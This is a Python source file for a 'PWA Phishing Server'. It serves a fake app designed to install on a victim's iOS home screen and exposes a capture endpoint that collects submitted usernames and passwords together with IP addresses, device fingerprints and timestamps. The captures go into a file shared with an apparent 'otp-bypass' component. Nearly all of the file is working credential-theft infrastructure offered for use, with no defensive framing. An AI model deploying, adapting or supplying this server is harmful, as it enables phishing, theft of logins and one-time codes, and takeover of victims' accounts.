#!/usr/bin/env python3
"""
PWA Phishing Server — Serves the fake app with proper headers for iOS PWA installation.
Handles capture endpoint and serves static files with correct MIME types and caching.

Usage:
    python3 server.py [--port 9446]
"""

import os
import sys
import json
import ssl
import argparse
from http.server import HTTPServer, SimpleHTTPRequestHandler
from datetime import datetime, timezone

CAPTURE_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', 'otp-bypass', 'captures.json')
BASE_DIR = os.path.dirname(os.path.abspath(__file__))

class PWAHandler(SimpleHTTPRequestHandler):
    def __init__(self, *args, **kwargs):
        super().__init__(*args, directory=BASE_DIR, **kwargs)
    
    def do_GET(self):
        # Serve index.html for root
        if self.path == '/' or self.path == '':
            self.path = '/index.html'
        
        super().do_GET()
    
    def do_POST(self):
        if '/__capture__' in self.path:
            content_length = int(self.headers.get('Content-Length', 0))
            body = self.rfile.read(content_length)
            
            try:
                data = json.loads(body.decode('utf-8'))
            except:
                data = {"raw": body.decode('utf-8', errors='replace')}
            
            # Add server-side metadata
            data['_remote_ip'] = self.client_address[0]
            data['_proxy_ip'] = self.headers.get('X-Forwarded-For', self.client_address[0])
            data['_timestamp'] = datetime.now(timezone.utc).isoformat()
            data['_source'] = 'pwa'
            
            # Print capture
            step = data.get('step', '?')
            user = data.get('username', '?')
            print(f"\n  \033[92m🎣 PWA CAPTURE [{step}]: {user}\033[0m")
            if data.get('password'):
                print(f"  \033[93m   Password: {'*' * len(data['password'])}\033[0m")
            if data.get('_fingerprint', {}).get('pwa') == 'yes':
                print(f"  \033[95m   📱 Running as installed PWA!\033[0m")
            
            # Save to shared captures file
            captures = []
            if os.path.exists(CAPTURE_FILE):
                try:
                    with open(CAPTURE_FILE, 'r') as f:
                        captures = json.load(f)
                except:
                    captures = []
            captures.append(data)
            try:
                with open(CAPTURE_FILE, 'w') as f:
                    json.dump(captures, f, indent=2)
            except Exception as e:
                print(f"  \033[91mFailed to save: {e}\033[0m")
            
            self.send_response(200)
            self.send_header('Content-Type', 'application/json')
            self.send_header('Access-Control-Allow-Origin', '*')
            self.end_headers()
            self.wfile.write(b'{"ok":true}')
            return
        
        self.send_error(404)
    
    def do_OPTIONS(self):
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', 'Content-Type')
        self.end_headers()
    
    def end_headers(self):
        # Add headers needed for PWA
        self.send_header('Service-Worker-Allowed', '/')
        # Cache service worker loosely
        if self.path and self.path.endswith('sw.js'):
            self.send_header('Cache-Control', 'no-cache')
        super().end_headers()
    
    def log_message(self, format, *args):
        # Suppress default logging for cleaner output
        if '/__capture__' not in str(args):
            pass  # Suppress static file logs

def main():
    parser = argparse.ArgumentParser(description='PWA Phishing Server')
    parser.add_argument('--port', type=int, default=9446, help='Port (default: 9446)')
    args = parser.parse_args()
    
    server = HTTPServer(('0.0.0.0', args.port), PWAHandler)
    print(f"""
\033[95m╔════════════════════════════════════════════════╗
║  \033[97m📱 PWA Phishing Server v1.0\033[95m                    ║
║  \033[90mFake app that installs on victim's home screen\033[95m ║
╚════════════════════════════════════════════════╝\033[0m

  \033[92m●\033[0m Running on port {args.port}
  \033[92m●\033[0m Captures → {CAPTURE_FILE}
  \033[90m  Ctrl+C to stop\033[0m
""")
    server.serve_forever()

if __name__ == '__main__':
    main()
